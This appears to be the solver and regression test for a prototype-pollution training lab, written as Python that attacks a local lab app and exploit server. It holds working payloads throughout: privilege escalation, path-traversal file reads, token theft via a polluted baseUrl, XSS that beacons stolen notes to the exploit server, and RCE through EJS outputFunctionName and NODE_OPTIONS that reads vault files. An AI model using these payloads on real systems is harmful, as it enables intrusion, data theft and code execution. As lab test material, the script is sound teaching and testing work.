#!/usr/bin/env python3
"""Solves every challenge of the Prototype pollution lab the intended way, over HTTP only.

    python3 labs/prototype-pollution/tests/solve.py               # all ten
    python3 labs/prototype-pollution/tests/solve.py label report  # only these

Each room of Heirloom is a JavaScript world of its own, so the solver restarts a room before
it bends it and after. Two attacks need somebody else's browser: the lab's own visitors open
the page the solver stores on the exploit server. It is the lab's regression test and, read
top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import json
import os
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "prototype-pollution"
APP = os.environ.get("PROTOTYPE_POLLUTION_APP_URL", "http://127.0.0.1:8460")
EXPLOIT = os.environ.get("PROTOTYPE_POLLUTION_EXPLOIT_URL", "http://localhost:8461")
URLS = [APP, EXPLOIT]

JSON = {"Accept": "application/json"}
server = Client(EXPLOIT)
pages = 0


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def restart(room):
    """Gives a room a new JavaScript world, and waits until it answers again."""
    need(Client(APP, follow=False).post("/%s/restart" % room).status in (200, 303), "the %s room would not restart" % room)
    deadline = time.monotonic() + 20
    while time.monotonic() < deadline:
        if Client(APP).get("/%s/" % room).status == 200:
            return
        time.sleep(0.3)             # a room with a process of its own takes a second to come back
    raise AssertionError("the %s room did not come back" % room)


def send(visitor, room, body, method="POST", path="/api"):
    """Sends a JSON body to a room as that visitor and returns the reply."""
    return visitor.request(method, "/%s%s" % (room, path), data=json.dumps(body).encode(), headers={"Content-Type": "application/json"})


def store(body):
    """Stores a page on the exploit server and returns its path."""
    global pages
    pages += 1
    saved = server.post("/_/save", {"path": "/p%d" % pages, "body": body, "headers": "Content-Type: text/html; charset=utf-8"}, headers=JSON).json()
    need(saved.get("ok"), "the page was not stored: %r" % saved)
    return "/p%d" % pages


def arrives(prefix, seconds=70):
    """Waits for a request on the exploit server whose path starts so. Returns its headers and body."""
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        for hit in server.get("/_/state.json").json()["hits"]:
            if hit["uri"].startswith(prefix):
                return hit["headers"], hit.get("body") or ""
        time.sleep(0.7)
    raise AssertionError("nothing arrived at %s on the exploit server" % prefix)


def lure(victim, address):
    """Stores a page that sends its visitor to an address of Heirloom, and sends somebody to it."""
    server.post("/_/clear", headers=JSON)
    path = store("<!doctype html><title>Seed swap</title><script>location = %s</script>" % json.dumps(address))
    need(server.post("/_/deliver", {"victim": victim, "path": path}, headers=JSON).json().get("ok"), "could not send %s" % victim)


# 1 ---------------------------------------------------------------------------------------
def own():
    """One field at a time is copied onto my card. A field called __proto__ replaces what my card inherits from."""
    restart("own")
    me = Client(APP)
    me.get("/own/")
    need(me.get("/own/vault").status == 403, "the vault should be closed to a new member")
    send(me, "own", {"keyholder": True, "name": "Mal"}, "PATCH", "/api/card")
    need(me.get("/own/vault").status == 403, "a member should not be able to write keyholder on their card")
    send(me, "own", {"__proto__": {"keyholder": True}}, "PATCH", "/api/card")
    flag = one_flag(me.get("/own/vault").text, "the seed vault")
    need(Client(APP).get("/own/vault").status == 403, "only my card changed: the vault should stay closed to everybody else")
    return flag


# 2 ---------------------------------------------------------------------------------------
def curator():
    """A merge that goes into every object goes into __proto__ too, and what it leaves there every object has."""
    restart("curator")
    me = Client(APP)
    me.get("/curator/")
    need(me.get("/curator/greenhouse").status == 403, "the committee's list should be closed to a member")
    send(me, "curator", {"curator": True}, path="/api/list")
    need(me.get("/curator/greenhouse").status == 403, "a member should not be able to write curator on their list")
    send(me, "curator", {"__proto__": {"curator": True}}, path="/api/list")
    flag = one_flag(me.get("/curator/greenhouse").text, "the committee's list")
    need(Client(APP).get("/curator/greenhouse").status == 200, "after that, every visitor of the room should be a curator")
    restart("curator")
    return flag


# 3 ---------------------------------------------------------------------------------------
def keyring():
    """Nothing is polluted here. The key is looked up in an object, and every object answers to a few names."""
    visitor = Client(APP)
    need(visitor.get("/keyring/api/stock", params={"key": "gh-0000"}).status == 401, "a wrong key should be refused")
    return one_flag(visitor.get("/keyring/api/stock", params={"key": "__proto__"}).text, "the greenhouse stock")


# 4 ---------------------------------------------------------------------------------------
def constructor():
    """The merge will not touch __proto__. The same object is two steps away by another road: constructor, prototype."""
    restart("constructor")
    me = Client(APP)
    me.get("/constructor/")
    send(me, "constructor", {"__proto__": {"steward": True}}, path="/api/plot")
    need(me.get("/constructor/ledger").status == 403, "__proto__ should be skipped in this room")
    send(me, "constructor", {"constructor": {"prototype": {"steward": True}}}, path="/api/plot")
    flag = one_flag(me.get("/constructor/ledger").text, "the waiting list")
    restart("constructor")
    return flag


# 5 ---------------------------------------------------------------------------------------
def signpost():
    """A setting is a name with dots. The name __proto__.partial sets what the page of the sign reads when nobody chose a footer."""
    restart("signpost")
    visitor = Client(APP)
    need(not FLAG_RE.search(visitor.get("/signpost/sign").text), "the sign should not show the almanac by itself")
    send(visitor, "signpost", {"key": "__proto__.partial", "value": "../../../var/lib/heirloom/signpost/almanac.txt"}, path="/api/settings")
    flag = one_flag(visitor.get("/signpost/sign").text, "the almanac")
    restart("signpost")
    return flag


# 6 ---------------------------------------------------------------------------------------
def courier():
    """The form's fields are grouped by name. A group called __proto__ sets where the depot is, and the room sends the depot its token."""
    restart("courier")
    server.post("/_/clear", headers=JSON)
    visitor = Client(APP)
    need(visitor.get("/courier/api/manifest").status == 401, "the manifest should want the depot's token")
    booked = visitor.post("/courier/book", {"address[street]": "1 Mill Lane", "address[town]": "Leek", "parcel[weight]": "2",
                                            "prefs[__proto__][baseUrl]": EXPLOIT})
    need(booked.status == 200, "the booking was refused: %d" % booked.status)
    headers, _ = arrives("/collect")
    token = headers.get("Authorization") or headers.get("authorization") or ""
    need(token.startswith("Bearer depot_"), "the depot's token did not come with the request: %r" % headers)
    flag = one_flag(visitor.get("/courier/api/manifest", headers={"Authorization": token}).text, "the manifest")
    restart("courier")
    return flag


# 7 ---------------------------------------------------------------------------------------
def finder():
    """The page reads its address into an object, group by group. A group called __proto__ names a script, and the page loads it."""
    script = "fetch('/finder/api/notes').then(r=>r.text()).then(t=>navigator.sendBeacon('%s/notes',t))" % EXPLOIT
    address = APP + "/finder/?q=bean&" + urllib.parse.urlencode({"__proto__[catalogue]": "data:text/javascript," + urllib.parse.quote(script)})
    lure("hazel", address)
    return one_flag(arrives("/notes")[1], "Hazel's notes")


# 8 ---------------------------------------------------------------------------------------
def potting():
    """The fragment parser skips __proto__, so the road is constructor.prototype. What it leaves there is on the cleaner's list of attributes."""
    note = "<img src=x onerror=\"fetch('/potting/api/bench').then(r=>r.text()).then(t=>navigator.sendBeacon('%s/bench',t))\">" % EXPLOIT
    address = APP + "/potting/?" + urllib.parse.urlencode({"note": note}) + "#constructor[prototype][onerror]=1"
    lure("rowan", address)
    return one_flag(arrives("/bench")[1], "Rowan's bench")


# 9 ---------------------------------------------------------------------------------------
def report():
    """The room runs another node with its environment. NODE_OPTIONS on the prototype is in every environment, and it loads a module of mine."""
    restart("report")
    visitor = Client(APP)
    need(not FLAG_RE.search(visitor.post("/report/run", {"batch": "2026-04"}).text), "a report should not show the vault by itself")
    module = "import{readFileSync}from'fs';console.log(readFileSync('/var/lib/heirloom/report/vault.txt','utf8'))"
    option = "--import=data:text/javascript;base64," + base64.b64encode(module.encode()).decode()
    send(visitor, "report", {"__proto__": {"NODE_OPTIONS": option}}, path="/api/preferences")
    flag = one_flag(visitor.post("/report/run", {"batch": "2026-04"}).text, "the report room's vault")
    restart("report")
    return flag


# 10 --------------------------------------------------------------------------------------
def label():
    """Three words are forbidden in the name of a setting. A list is not a word, and EJS 3.1.6 writes one of its options into the code of the template."""
    restart("label")
    visitor = Client(APP)
    for name in ("__proto__.outputFunctionName", ["__proto__", "outputFunctionName"], "constructor.prototype.outputFunctionName"):
        need(send(visitor, "label", {"key": name, "value": "x"}, path="/api/settings").status == 400, "the name %r should be refused" % (name,))
    code = "x;return process.mainModule.require('child_process').execSync('cat /var/lib/heirloom/label/vault.txt').toString();x"
    need(send(visitor, "label", {"key": [["__proto__"], "outputFunctionName"], "value": code}, path="/api/settings").status == 200, "a list inside the list should pass")
    flag = one_flag(visitor.post("/label/print", {"variety": "Black Krim", "sown": "April"}).text, "the print shop's vault")
    restart("label")
    return flag


CHALLENGES = [
    ("own", own), ("curator", curator), ("keyring", keyring), ("constructor", constructor), ("signpost", signpost),
    ("courier", courier), ("finder", finder), ("potting", potting), ("report", report), ("label", label),
]


def isolation():
    """What must not work: a room bent out of shape bends no other room, and a room's system user reads no other room's files."""
    problems = []
    visitor = Client(APP)

    def check(condition, message):
        if not condition:
            problems.append(message)

    for room in ("curator", "constructor", "signpost", "courier", "report", "label"):
        restart(room)

    # what is left on the prototype of one room is not on anybody else's
    visitor.get("/curator/")
    send(visitor, "curator", {"__proto__": {"curator": True, "steward": True, "keyholder": True, "partial": "../../../var/lib/heirloom/signpost/almanac.txt"}}, path="/api/list")
    check(visitor.get("/curator/greenhouse").status == 200, "the seed lists room should be bent for this check")
    visitor.get("/constructor/")
    visitor.get("/own/")
    check(visitor.get("/constructor/ledger").status == 403, "pollution in one room reaches the allotments")
    check(visitor.get("/own/vault").status == 403, "pollution in one room reaches the membership room")
    check(not FLAG_RE.search(visitor.get("/signpost/sign").text), "pollution in one room reaches the signpost")
    check(visitor.get("/").status == 200 and visitor.get("/keyring/").status == 200, "pollution in one room breaks the front desk")
    restart("curator")
    visitor.get("/curator/")
    check(visitor.get("/curator/greenhouse").status == 403, "a restart does not give the room a new world")

    # each merge falls to its own form only
    send(visitor, "curator", {"constructor": {"prototype": {"curator": True}}}, path="/api/list")
    check(Client(APP).get("/curator/greenhouse").status == 403, "the seed lists fall to the constructor form as well")
    restart("curator")
    send(visitor, "signpost", {"key": "sign.partial", "value": "../../../var/lib/heirloom/signpost/almanac.txt"}, path="/api/settings")
    check(not FLAG_RE.search(visitor.get("/signpost/sign").text), "a setting of the sign is taken for a footer")
    restart("signpost")

    # the room that can be made to read files reads its own almanac, and nothing the front desk was told
    for wanted in ("etc/websec/heirloom.json", "proc/self/fd/0", "proc/self/environ", "etc/websec/app.php",
                   "var/lib/heirloom/report/vault.txt", "var/lib/heirloom/label/vault.txt"):
        restart("signpost")
        send(visitor, "signpost", {"key": "__proto__.partial", "value": "../../../" + wanted}, path="/api/settings")
        seen = visitor.get("/signpost/sign").text
        check(not FLAG_RE.search(seen) and "secrets" not in seen, "the signpost can read /%s" % wanted)
    restart("signpost")

    # doors and keys
    for key in ("", "gh-", "nothing", "0"):
        check(visitor.get("/keyring/api/stock", params={"key": key}).status == 401, "the greenhouse takes the key %r" % key)
    check(visitor.get("/courier/api/manifest", headers={"Authorization": "Bearer depot_0000"}).status == 401, "the manifest takes any token")
    check(visitor.get("/finder/visit", params={"pass": "0" * 64}).status == 403, "Hazel's door opens without its key")
    check(visitor.get("/potting/visit", params={"pass": "0" * 64}).status == 403, "Rowan's door opens without its key")
    check(not FLAG_RE.search(visitor.get("/finder/api/notes").text + visitor.get("/potting/api/bench").text), "a visitor's own notes have a flag in them")

    # a room that runs programs runs them as itself: it reads its own vault and nobody else's
    others = "/var/lib/heirloom/report/vault.txt /var/lib/heirloom/signpost/almanac.txt /etc/websec/heirloom.json /etc/websec/app.php /var/lib/websec/seed/own"
    code = "x;return process.mainModule.require('child_process').execSync('id -un; cat %s 2>&1; true').toString();x" % others
    send(visitor, "label", {"key": [["__proto__"], "outputFunctionName"], "value": code}, path="/api/settings")
    seen = visitor.post("/label/print", {"variety": "x", "sown": "y"}).text
    check("hllabel" in seen, "the labels room does not run as its own user: %r" % seen[-200:])
    check(not FLAG_RE.search(seen) and "depot_" not in seen and "secrets" not in seen, "the labels room can read what belongs to other rooms")
    restart("label")
    module = "import{execSync}from'child_process';console.log(execSync('id -un; cat /var/lib/heirloom/label/vault.txt /var/lib/heirloom/signpost/almanac.txt /etc/websec/heirloom.json 2>&1; true').toString())"
    send(visitor, "report", {"__proto__": {"NODE_OPTIONS": "--import=data:text/javascript;base64," + base64.b64encode(module.encode()).decode()}}, path="/api/preferences")
    seen = visitor.post("/report/run", {"batch": "2026-04"}).text
    check("hlreport" in seen, "the report room does not run as its own user: %r" % seen[-200:])
    check(not FLAG_RE.search(seen), "the report room can read what belongs to other rooms")
    restart("report")
    check(not FLAG_RE.search(visitor.post("/report/run", {"batch": "2026-04"}).text), "the report room is still bent after a restart")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
